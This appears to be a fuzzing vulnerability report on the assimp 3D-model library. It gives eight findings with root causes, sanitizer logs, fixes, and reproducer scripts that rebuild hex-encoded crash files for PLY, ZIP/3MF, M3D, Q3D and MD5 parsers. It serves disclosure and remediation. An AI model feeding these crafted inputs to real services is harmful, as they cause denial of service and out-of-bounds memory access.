# assimp

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-704, CWE-682
**Upstream report**: [#6760](https://github.com/assimp/assimp/issues/6760), [#6761](https://github.com/assimp/assimp/issues/6761)
**Evidence type**: UBSAN

---


## Finding 1: PLY header parsing: heap out-of-bounds read (1 byte) in IOStreamBuffer::getNextLine (matches ground-truth oss-fuzz 24465)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `include/assimp/IOStreamBuffer.h:293/307 in IOStreamBuffer<char>::getNextLine (via PLYImporter::InternReadFile -> PLY::DOM::ParseHeader)`

**Root cause.** The PLY importer reads its header line-by-line through a fixed 1 MB IOStreamBuffer<char> (constructed at PlyLoader.cpp:163; open() shrinks the logical cache to the file size). getNextLine lacks cache-block-end / EOF boundary guards: when the header's last line is not separated from 'end_header' by a newline, or a header line runs past the logical end of the file, m_cachePos advances until it passes the end of the underlying cache vector (ASan shows the access exactly 0 bytes past a 1,048,576-byte region) and IsLineEnd(m_cache[m_cachePos]) at IOStreamBuffer.h:293/307 performs a 1-byte out-of-bounds READ. This is the assimp 5.0.1 bug later fixed for oss-fuzz issue 24465, reached here through the PLY importer.

**Impact.** A single crafted PLY file lets an attacker crash the parsing process via an ASan abort (denial of service). The 1 out-of-bounds byte can be copied into the line buffer and take part in subsequent PLY header token matching, causing observable parsing differences (a marginal 1-byte heap content disclosure). There is no evidence this directly escalates to code execution; primary impact is DoS with weak information leakage.

**Remediation.** Guard every cache access in getNextLine/getNextDataLine: when readNextBlock() returns false (EOF), return false immediately instead of dereferencing m_cache again, and never let the line index / m_cachePos run past the current block boundary when continuing across blocks. This matches the upstream fix for oss-fuzz 24465; add regression tests for PLY/OBJ inputs whose final header line has no trailing newline.

**Reproduction.**

- PoC file: `id:000006,sig:06,src:000008,time:1291,execs:2510,op:quick,pos:145`
- Exit code: `134`

```
Reading 206 bytes from afl_crashes/id:000006,sig:06,src:000008,time:1291,execs:2510,op:quick,pos:145
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Stanford Polygon Library (PLY) Importer.
=================================================================
==144759==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7bb8d82c2800 at pc 0x5567f5a6705f bp 0x7ffe452d6970 sp 0x7ffe452d6968
READ of size 1 at 0x7bb8d82c2800 thread T0
    #0 0x5567f5a6705e in Assimp::IOStreamBuffer<char>::getNextLine(std::vector<char, std::allocator<char> >&) /src/assimp/include/assimp/IOStreamBuffer.h:293:19
    #1 0x5567f5a83ef9 in Assimp::PLY::DOM::ParseHeader(Assimp::IOStreamBuffer<char>&, std::vector<char, std::allocator<char> >&, bool) /src/assimp/code/AssetLib/Ply/PlyParser.cpp:427:26
    #2 0x5567f5a896ba in Assimp::PLY::DOM::ParseInstanceBinary(...) /src/assimp/code/AssetLib/Ply/PlyParser.cpp:497:19
    #3 0x5567f5a62583 in Assimp::PLYImporter::InternReadFile(...) /src/assimp/code/AssetLib/Ply/PlyLoader.cpp:206:18
    #4 0x5567f69710e0 in Assimp::BaseImporter::ReadFile(...) /src/assimp/code/Common/BaseImporter.cpp:111:9
    #5 0x5567f52407e1 in Assimp::Importer::ReadFile(char const*, unsigned int) /src/assimp/code/Common/Importer.cpp:675:30
    #6 0x5567f523ca9d in Assimp::Importer::ReadFileFromMemory(void const*, unsigned long, unsigned int, char const*) /src/assimp/code/Common/Importer.cpp:512:5
    #7 0x5567f5149ccc in LLVMFuzzerTestOneInput /src/harness.c:35:31
0x7bb8d82c2800 is located 0 bytes after 1048576-byte region [0x7bb8d81c2800,0x7bb8d82c2800)
allocated by thread T0 here:
    #6 0x5567f5a61e27 in Assimp::IOStreamBuffer<char>::IOStreamBuffer(unsigned long) /src/assimp/include/assimp/IOStreamBuffer.h:139:13
    #7 0x5567f5a61e27 in Assimp::PLYImporter::InternReadFile(...) /src/assimp/code/AssetLib/Ply/PlyLoader.cpp:163:26
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/assimp/include/assimp/IOStreamBuffer.h:293:19 
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v1.ply').write_bytes(binascii.unhexlify('706c790a666f726d61742062696e6172795f6c69312e300a656c656d656e742076657274657820330a70726f706572747920666c6f617420780a70726f706572747920666c6f617420790a70726f706572747920666c6f6174207a0a656c656d656e74206661636520310a70726f7065727479206c69737420756368617220696e74207665727465785f696e646963657334656e645f6865616465720a0000000000000000000000000000803f0000000000000000000000000000803f0000000003000000000100000002000000'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v1.ply
# expected: AddressSanitizer: heap-buffer-overflow READ of size 1 @ IOStreamBuffer.h:293 in IOStreamBuffer<char>::getNextLine (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 2: ZIP/3MF/Collada sniffing path calls IOSystem2Unzip callbacks through a function pointer with mismatched signature (UBSan function trap)

- **Severity**: medium
- **CWE**: CWE-843
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `code/Common/ZipArchiveIOSystem.cpp IOSystem2Unzip::seek/read/write callbacks -> contrib/unzip/ioapi.c call_zseek64 / unzip.c:271 unzSearchCentralDir`

**Root cause.** Assimp casts its C++ static member callbacks (e.g. IOSystem2Unzip::seek(voidpf,voidpf,uLong,int), declared lines 66-73) into contrib/unzip's zlib_filefunc_def table via C-style casts ((seek_file_func)seek, ZipArchiveIOSystem.cpp:150). unzip then calls them through the function pointer (ioapi.c call_zseek64 -> unzip.c:271 unzSearchCentralDir) with zlib's expected signature/calling convention. The type mismatch hidden by the C cast is caught by the UBSan function sanitizer at the call site: `Function called with mismatched signature` -> __clang_trap_msg -> SIGILL, aborting the process. It is reachable from D3MFImporter::CanRead (ZipArchiveIOSystem::isZipArchive:529) and Collada zip sniffing/parsing paths.

**Impact.** Real C undefined behaviour: arguments are interpreted with the wrong type/width, which can cause stack-argument misalignment, logic bypasses and instability; here it aborts with SIGILL (DoS). Not a direct memory-safety violation but a genuine defect, classified as a UBSan ub_issue.

**Remediation.** Remove the function-pointer type punning: provide callbacks whose signature exactly matches the zlib typedef (use the zlib_filefunc64_def / zseek64_file family where the offset width differs), or add an adaptor layer that never narrows/widens parameters; keep -fsanitize=function builds as a regression test.

**Reproduction.**

- PoC file: `id:000000,sig:04,src:000000,time:15522,execs:6068,op:havoc,rep:8`
- Exit code: `134`

```
Reading 175 bytes from afl_crashes/id:000000,sig:04,src:000000,time:15522,execs:6068,op:havoc,rep:8
Info,  T0: Load $$$___magic___$$$.
AddressSanitizer:DEADLYSIGNAL
=================================================================
==144537==ERROR: AddressSanitizer: ILL on unknown address 0x55b5005dc6b7 (pc 0x55b5005dc6b7 bp 0x7ffea343a150 sp 0x7ffea343a140 T0)
    #0 0x55b5005dc6b7 in __clang_trap_msg$Undefined Behavior Sanitizer$Function called with mismatched signature /src/assimp/contrib/unzip/ioapi.c
    #1 0x55b5005dc6b7 in call_zseek64 /src/assimp/contrib/unzip/ioapi.c
    #2 0x55b50023ec8e in unzSearchCentralDir /src/assimp/contrib/unzip/unzip.c:271:9
    #3 0x55b50023ec8e in unzOpenInternal /src/assimp/contrib/unzip/unzip.c:384:19
    #4 0x55b50023e8d3 in unzOpen2 /src/assimp/contrib/unzip/unzip.c:516:16
    #5 0x55b50034f49c in Assimp::ZipArchiveIOSystem::Implement::Implement(...) /src/assimp/code/Common/ZipArchiveIOSystem.cpp:349:23
    #6 0x55b500354b91 in Assimp::ZipArchiveIOSystem::isZipArchive(...) /src/assimp/code/Common/ZipArchiveIOSystem.cpp:529:15
    #7 0x55b5001bb6b4 in Assimp::D3MFImporter::CanRead(...) /src/assimp/code/AssetLib/3MF/D3MFImporter.cpp:103:14
AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: ILL /src/assimp/contrib/unzip/ioapi.c in __clang_trap_msg$Undefined Behavior Sanitizer$Function called with mismatched signature
==144537==ABORTING
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v2.bin').write_bytes(binascii.unhexlify('706c747920666c6f617420797920666c6f6174200a70726f70657279e8666f08080808080808080808080808080808726d617420004063696920312e300a636f6d6d656e742072756c6e50696c6f74313131317fff3131313131313131313131313131310a70726f706572747920666c6f617420780a70726f706572747920666c6f617420790a70726f706572747920666c6f6174207a0a656e645f6865616465720a302e3020302e3020302e300a'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v2.bin
# expected: AddressSanitizer: ILL __clang_trap_msg$Undefined Behavior Sanitizer$Function called with mismatched signature @ contrib/unzip/ioapi.c call_zseek64 (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 3: M3D input triggers RemoveRedundantMaterials ai_assert(iNewNum>0) failure -> abort (debug-build DoS)

- **Severity**: low
- **CWE**: CWE-617
- **Sanitizer**: None (ai_assert / debug assertion)
- **Location**: `code/PostProcessing/RemoveRedundantMaterials.cpp:175 ai_assert(iNewNum > 0)`

**Root cause.** The M3D ('3dmo') importer can produce a scene that contains materials but no mesh references them; when RemoveRedundantMatsProcess removes all unreferenced materials, iNewNum stays 0 and ai_assert(iNewNum>0) at RemoveRedundantMaterials.cpp:175 fails and aborts. ai_assert is only compiled when ASSIMP_BUILD_DEBUG is defined (this fuzz binary is a debug build); it compiles away in release builds.

**Impact.** Only debug/fuzz builds can be DoSed with a single file (SIGABRT); in release builds ai_assert is a no-op, so there is no runtime impact. Not a memory-safety vulnerability.

**Remediation.** Replace the input-influenced assertion with explicit error handling: if iNewNum==0, fail gracefully or skip the material rebuild instead of asserting; never use ai_assert to validate untrusted input.

**Reproduction.**

- PoC file: `id:000000,sig:06,src:000009,time:2999,execs:11954,op:ext_UO,pos:0`
- Exit code: `134`

```
Reading 258 bytes from afl_crashes/id:000000,sig:06,src:000009,time:2999,execs:11954,op:ext_UO,pos:0
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Model 3D Importer.
Info,  T0: Import root directory is './'
Info,  T0: Entering post processing pipeline
ai_assert failure in /src/assimp/code/PostProcessing/RemoveRedundantMaterials.cpp(175): iNewNum > 0
(exit code 134 = SIGABRT; the same content reproduces twice before ABORTING, this is the real log verbatim)
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v3.m3d').write_bytes(binascii.unhexlify('33646d6f617261204642582042696e6172792020001a00e81c000063000000000000000000000012464258486561646572457874656e73696f6e5600000001000000050000000a46425856657273696f6e49e81c000000000000000000000000000000b60000000000000000000000074f626a65637473a90000000300000020000000054d6f64656c4ce8030000000000005308000000526f6f744e6f646553050000004d6f64656c000000000000000000000000000201000000000000000000000b436f6e6e656374696f6e73f50000000300000019000000014353020000004f4f4ce8030000000000004c000000000000000000000000000000000000000000'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v3.m3d
# expected: ai_assert failure in RemoveRedundantMaterials.cpp(175): iNewNum > 0 -> SIGABRT (rc=134, requires an ASSIMP_BUILD_DEBUG build)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 4: PLY 'element vertex' count unbounded -> ~44.9 GB allocation -> OOM DoS

- **Severity**: medium
- **CWE**: CWE-789
- **Sanitizer**: AddressSanitizer
- **Location**: `code/AssetLib/Ply/PlyLoader.cpp:459 in PLYImporter::LoadVertex (new aiVector3D[mNumVertices])`

**Root cause.** The count N in the PLY header `element vertex N` is parsed from text and used directly as the array size (PlyLoader.cpp:459 new aiVector3D[mGeneratedMesh->mNumVertices]) without any upper-bound or file-size consistency check. In the POC N is huge (decimal 111111111111; after parsing still yields a 0xa70dc1554 ≈ 44.9 GB request), which the ASan allocator rejects and aborts.

**Impact.** A single 134-byte PLY file makes the process request ~44.9 GB of heap and abort: an unauthenticated resource-exhaustion DoS, usable in upload/URL-fetch pipelines to amplify.

**Remediation.** Validate element counts after parsing: N*per-element-size must not substantially exceed the remaining file size, and enforce a hard cap (compare against the IOStreamBuffer file size); raise DeadlyImportError instead of allocating.

**Reproduction.**

- PoC file: `id:000005,sig:06,src:000007,time:75681,execs:24303,op:havoc,rep:1`
- Exit code: `134`

```
Reading 134 bytes from afl_crashes/id:000005,sig:06,src:000007,time:75681,execs:24303,op:havoc,rep:1
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Stanford Polygon Library (PLY) Importer.
=================================================================
==144730==ERROR: AddressSanitizer: out of memory: allocator is trying to allocate 0xa70dc1554 bytes
    #0 0x55ac9765b92d in operator new[](unsigned long) .../asan_new_delete.cpp:111:37
    #1 0x55ac97f8391d in Assimp::PLYImporter::LoadVertex(...) /src/assimp/code/AssetLib/Ply/PlyLoader.cpp:459:41
    #2 0x55ac97f99764 in Assimp::PLY::ElementInstanceList::ParseInstanceList(...) /src/assimp/code/AssetLib/Ply/PlyParser.cpp:574:29
    #3 0x55ac97f988f1 in Assimp::PLY::DOM::ParseElementInstanceLists(...) /src/assimp/code/AssetLib/Ply/PlyParser.cpp
    #4 0x55ac97f9db47 in Assimp::PLY::DOM::ParseInstance(...) /src/assimp/code/AssetLib/Ply/PlyParser.cpp:535:19
    #5 0x55ac97f7595a in Assimp::PLYImporter::InternReadFile(...) /src/assimp/code/AssetLib/Ply/PlyLoader.cpp:192:18
==144730==HINT: if you don't care about these errors you may set allocator_may_return_null=1
SUMMARY: AddressSanitizer: out-of-memory /src/assimp/code/AssetLib/Ply/PlyLoader.cpp:459:41 in Assimp::PLYImporter::LoadVertex(...)
==144730==ABORTING
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v4.ply').write_bytes(binascii.unhexlify('706c790a666f726d617420617363696920312e300a636f6d6d656e742056756c6e50696c6f7420504c590a656c656d656e7420766572746578203131313131313131313131316c6f617420780a70726f706572747920666c6f617420790a70726f706572747920666c6f6174207a0a656e645f6865616465720a302e3020302e3020302e300a'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v4.ply
# expected: AddressSanitizer: out of memory: allocator is trying to allocate 0xa70dc1554 bytes @ PlyLoader.cpp:459 (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 5: Malformed PLY mesh triggers TriangulateProcess ai_assert(numOut==mNumFaces) failure -> abort (debug-build DoS)

- **Severity**: low
- **CWE**: CWE-617
- **Sanitizer**: None (ai_assert / debug assertion)
- **Location**: `code/PostProcessing/TriangulateProcess.cpp:244 ai_assert(numOut == pMesh->mNumFaces)`

**Root cause.** PLY faces whose vertex indices disagree with the declared vertex count yield an invalid mesh; when TriangulateProcess::TriangulateMesh finishes, the number of output faces differs from pMesh->mNumFaces, so ai_assert(numOut==pMesh->mNumFaces) at TriangulateProcess.cpp:244 fails and aborts. Only active in ASSIMP_BUILD_DEBUG builds.

**Impact.** 18 variants trigger it reliably; only debug/fuzz builds are affected (SIGABRT), no effect on release. The same root cause family (unvalidated face indices) shows up as the real OOB reads/writes V6/V10/V11/V12 in release builds.

**Remediation.** Validate in the importer that every face vertex index is < the vertex count (reject invalid meshes), and demote this ai_assert to recoverable error handling.

**Reproduction.**

- PoC file: `id:000001,sig:06,src:000008,time:560,execs:2341,op:quick,pos:40`
- Exit code: `134`

```
Reading 206 bytes from afl_crashes/id:000001,sig:06,src:000008,time:560,execs:2341,op:quick,pos:40
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Stanford Polygon Library (PLY) Importer.
Info,  T0: Entering post processing pipeline
ai_assert failure in /src/assimp/code/PostProcessing/TriangulateProcess.cpp(244): numOut != pMesh->mNumFaces
(exit code 134 = SIGABRT)
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v5.ply').write_bytes(binascii.unhexlify('706c790a666f726d61742062696e6172795f6c69312e300a656c656d656e742076657274657820337a70726f706572747920666c6f617420780a70726f706572747920666c6f617420790a70726f706572747920666c6f6174207a0a656c656d656e74206661636520310a70726f7065727479206c69737420756368617220696e74207665727465785f696e64696365730a656e645f6865616465720a0000000000000000000000000000803f0000000000000000000000000000803f0000000003000000000100000002000000'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v5.ply
# expected: ai_assert failure in TriangulateProcess.cpp(244): numOut != pMesh->mNumFaces -> SIGABRT (rc=134, requires an ASSIMP_BUILD_DEBUG build)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 6: Malformed PLY mesh -> out-of-bounds memcpy SEGV in TriangulateMesh (memory corruption)

- **Severity**: high
- **CWE**: CWE-787
- **Sanitizer**: AddressSanitizer
- **Location**: `code/PostProcessing/TriangulateProcess.cpp:384 TriangulateMesh -> memcpy`

**Root cause.** The PLY importer does not bound-check face vertex indices (a face may reference non-existent vertices); the resulting invalid polygon reaches TriangulateProcess::TriangulateMesh, which copies vertex data using out-of-range indices during polygon fan/ear-cutting, and the memcpy at TriangulateProcess.cpp:384 accesses an invalid address -> SEGV. ASan reports a READ on an unknown address originating in the memcpy/memmove routine.

**Impact.** Real memory corruption: an OOB source address crashes the process. Under ASan it aborts deterministically; in an unhardened release build the illegal memcpy reads/writes beyond the vertex buffer at an attacker-influenced offset, providing a corruption primitive that could, with heap grooming, lead to further control-flow compromise.

**Remediation.** (1) Make the PLY importer validate that every face vertex index < mNumVertices; (2) in TriangulateMesh, check idx bounds before touching verts[idx] / temp_verts so the memcpy source/destination can never go OOB.

**Reproduction.**

- PoC file: `id:000008,sig:06,src:000008,time:2314,execs:2630,op:quick,pos:193`
- Exit code: `134`

```
Reading 206 bytes from afl_crashes/id:000008,sig:06,src:000008,time:2314,execs:2630,op:quick,pos:193
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Stanford Polygon Library (PLY) Importer.
Info,  T0: Entering post processing pipeline
AddressSanitizer:DEADLYSIGNAL
=================================================================
==144790==ERROR: AddressSanitizer: SEGV on unknown address 0x7b9835c67d4c (pc 0x7f57be0c09a0 ...)
==144790==The signal is caused by a READ memory access.
    #0 0x7f57be0c09a0  string/../sysdeps/x86_64/multiarch/memmove-vec-unaligned-erms.S:416
    #1 0x561340bd286b in __asan_memcpy .../asan_interceptors_memintrinsics.cpp:63:3
    #2 0x5613425e9cc0 in Assimp::TriangulateProcess::TriangulateMesh(aiMesh*) /src/assimp/code/PostProcessing/TriangulateProcess.cpp:384:35
    #3 0x5613425e7dfa in Assimp::TriangulateProcess::Execute(aiScene*) /src/assimp/code/PostProcessing/TriangulateProcess.cpp:191:18
    #4 0x5613424582a0 in Assimp::BaseProcess::ExecuteOnScene(Assimp::Importer*) /src/assimp/code/Common/BaseProcess.cpp:78:9
    #5 0x561340d19baa in Assimp::Importer::ApplyPostProcessing(unsigned int) /src/assimp/code/Common/Importer.cpp:807:22
AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV string/../sysdeps/x86_64/multiarch/memmove-vec-unaligned-erms.S:416
==144790==ABORTING
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v6.ply').write_bytes(binascii.unhexlify('706c790a666f726d61742062696e6172795f6c69312e300a656c656d656e742076657274657820330a70726f706572747920666c6f617420780a70726f706572747920666c6f617420790a70726f706572747920666c6f6174207a0a656c656d656e74206661636520310a70726f7065727479206c69737420756368617220696e74207665727465785f696e64696365730a656e645f6865616465720a0000000000000000000000000000803f0000000000000000000000000000803f0000000017000000000100000002000000'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v6.ply
# expected: AddressSanitizer: SEGV (READ, memcpy) @ TriangulateProcess.cpp:384 TriangulateMesh (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 7: Quick3D material/mesh counts unbounded -> vector::reserve requests ~2.19 TB -> allocation abort (OOM DoS)

- **Severity**: medium
- **CWE**: CWE-789
- **Sanitizer**: AddressSanitizer
- **Location**: `code/AssetLib/Q3D/Q3DLoader.cpp:141 in Q3DImporter::InternReadFile (std::vector<Material>::reserve)`

**Root cause.** Right after the Quick3D header magic ('quick3Do'/'quick3Ds'), the 4-byte fields numMeshes/numMats/numTextures are taken straight from the input (Q3DLoader.cpp:130-135) and used without bounds checks in materials.reserve(numMats)/meshes.reserve(numMeshes) (line 141). The POC steers these fields to large numbers embedded in FBX payload bytes, so reserve requests 0x1fc8ef7fca0 ≈ 2.19 TB (another variant ≈1.71 TB), exceeding the ASan allocation cap -> allocation-size-too-big abort.

**Impact.** A 258-byte file triggers an astronomical reserve and aborts the process: unauthenticated resource-exhaustion DoS.

**Remediation.** Before reserve/allocating, validate numMeshes/numMats/numTextures against the remaining file length and enforce hard caps (or stream objects with push_back instead of pre-reserving).

**Reproduction.**

- PoC file: `id:000002,sig:06,src:000009,time:3087,execs:12130,op:ext_UO,pos:0`
- Exit code: `134`

```
Reading 258 bytes from afl_crashes/id:000002,sig:06,src:000009,time:3087,execs:12130,op:ext_UO,pos:0
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Quick3D Importer.
Info,  T0: Import root directory is './'
Info,  T0: Quick3D File format version: FB
=================================================================
==144642==ERROR: AddressSanitizer: requested allocation size 0x1fc8ef7fca0 (0x1fc8ef80ca0 after adjustments for alignment, red zones etc.) exceeds maximum supported size of 0x10000000000 (thread T0)
    #6 0x5618f0509af9 in Assimp::Q3DImporter::InternReadFile(...) /src/assimp/code/AssetLib/Q3D/Q3DLoader.cpp:141:15
    #7 0x5618f09f40e0 in Assimp::BaseImporter::ReadFile(...) /src/assimp/code/Common/BaseImporter.cpp:111:9
==144642==HINT: if you don't care about these errors you may set allocator_may_return_null=1
SUMMARY: AddressSanitizer: allocation-size-too-big /src/assimp/code/AssetLib/Q3D/Q3DLoader.cpp:141:15 in Assimp::Q3DImporter::InternReadFile(...)
==144642==ABORTING
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v7.q3o').write_bytes(binascii.unhexlify('717569636b33446f4642582042696e6172792020001a00e81c000063000000000000000000000012464258486561646572457874656e73696f6e5600000001000000050000000a46425856657273696f6e49e81c000000000000000000000000000000b60000000000000000000000074f626a65637473a90000000300000020000000054d6f64656c4ce8030000000000005308000000526f6f744e6f646553050000004d6f64656c000000000000000000000000000201000000000000000000000b436f6e6e656374696f6e73f50000000300000019000000014353020000004f4f4ce8030000000000004c000000000000000000000000000000000000000000'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v7.q3o
# expected: AddressSanitizer: requested allocation size 0x1fc8ef7fca0 exceeds maximum supported size @ Q3DLoader.cpp:141 (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

## Finding 8: MD5 mesh comment-stripping RemoveLineComments strncmp OOB read (1B) -- first MD5-importer memory-safety finding

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `code/Common/RemoveComments.cpp:72 CommentRemover::RemoveLineComments -> strncmp (via MD5Importer::LoadMD5MeshFile, MD5Loader.cpp:352)`

**Root cause.** The MD5 importer slurps the whole file into mBuffer (here 236 bytes, via LoadFileIntoMemory) and hands it to CommentRemover::RemoveLineComments to strip '//' comments. At RemoveComments.cpp:72 it compares the comment marker with strncmp(szBuffer, szComment, len) while scanning the line; when the end of a line sits at the very end of the buffer (not NUL/newline terminated), strncmp reads 1 byte past the 236-byte region. ASan: READ of size 1 at 0 bytes after 236-byte region.

**Impact.** A genuine OOB read: can crash the process (ASan abort); the leaked byte participates in strncmp so there is marginal heap-content disclosure / parsing difference. The input also contains DXF fragments but is picked by the MD5 importer, showing content sniffing is very permissive.

**Remediation.** Ensure LoadFileIntoMemory NUL-terminates its buffer (allocate +1 and write '\0'), or use bounded comparison in RemoveLineComments that explicitly checks for end-of-buffer; add end-of-buffer guards in RemoveComments.cpp.

**Reproduction.**

- PoC file: `id:000008,sig:06,src:000011,time:74042,execs:105793,op:havoc,rep:2`
- Exit code: `134`

```
Reading 235 bytes from afl_crashes/id:000008,sig:06,src:000011,time:74042,execs:105793,op:havoc,rep:2
Info,  T0: Load $$$___magic___$$$.
Info,  T0: Found a matching importer for this file format: Doom 3 / MD5 Mesh Importer.
=================================================================
==144800==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7c3f247e0b2c at pc 0x55e61830cd35 ...
READ of size 1 at 0x7c3f247e0b2c thread T0
    #0 0x55e61830cd34 in strncmp .../sanitizer_common_interceptors.inc:536:3
    #1 0x55e619caf97a in Assimp::CommentRemover::RemoveLineComments(char const*, char*, char) /src/assimp/code/Common/RemoveComments.cpp:72:14
    #2 0x55e618a2a532 in Assimp::MD5Importer::LoadMD5MeshFile() /src/assimp/code/AssetLib/MD5/MD5Loader.cpp:352:5
    #3 0x55e618a1f3ba in Assimp::MD5Importer::InternReadFile(...) /src/assimp/code/AssetLib/MD5/MD5Loader.cpp:158:13
0x7c3f247e0b2c is located 0 bytes after 236-byte region [0x7c3f247e0a40,0x7c3f247e0b2c)
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/assimp/code/Common/RemoveComments.cpp:72:14 in Assimp::CommentRemover::RemoveLineComments(char const*, char*, char)
==144800==ABORTING
```

**Reproducer command.**

```bash
# 1) rebuild the trigger input file from the POC (poc_hex) embedded in this report
python3 - <<'PY'
import binascii, pathlib
pathlib.Path('poc_v8.md5mesh').write_bytes(binascii.unhexlify('300a53454354494f4e0a320a454e5449544945530a300a504f4c594c494e450a380a300a36360a310a37300a36340a37310a330a37320a6e616d653d226d657465310a300a5645525445580a380a300a31300a302e300a32300a302e300a33300a302e300a300a5645525445580a380a300a31300a312e300a32300a302e300a33300a302e300a300a5645525445580a380a300a31300a302e304d443556657273696f6e2031300a0a32300a312e300a33300a302e300a300a5645525445580a380a300a37310a310a37320a320a37330a330a300a534551454e440a300a454e445345430a300a454f460a'))
PY
# 2) run the official assimp_fuzzer (harness=fuzz/assimp_fuzzer.cc -> Importer::ReadFileFromMemory,
#    ASAN+UBSAN build; reads the file from argv[1] and performs one parse)
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:handle_sigill=1 ./assimp_fuzzer poc_v8.md5mesh
# expected: AddressSanitizer: heap-buffer-overflow READ of size 1 (0 bytes after 236-byte region) @ RemoveComments.cpp:72 strncmp (rc=134)

Build notes: compile the official fuzz/assimp_fuzzer.cc with clang/AFL++ against the assimp 5.0.1 source and link the static libassimp+zlib (with -fsanitize=address,undefined), equivalent to the oss-fuzz project.yaml build; then run the crash file directly as argv[1].
```

---

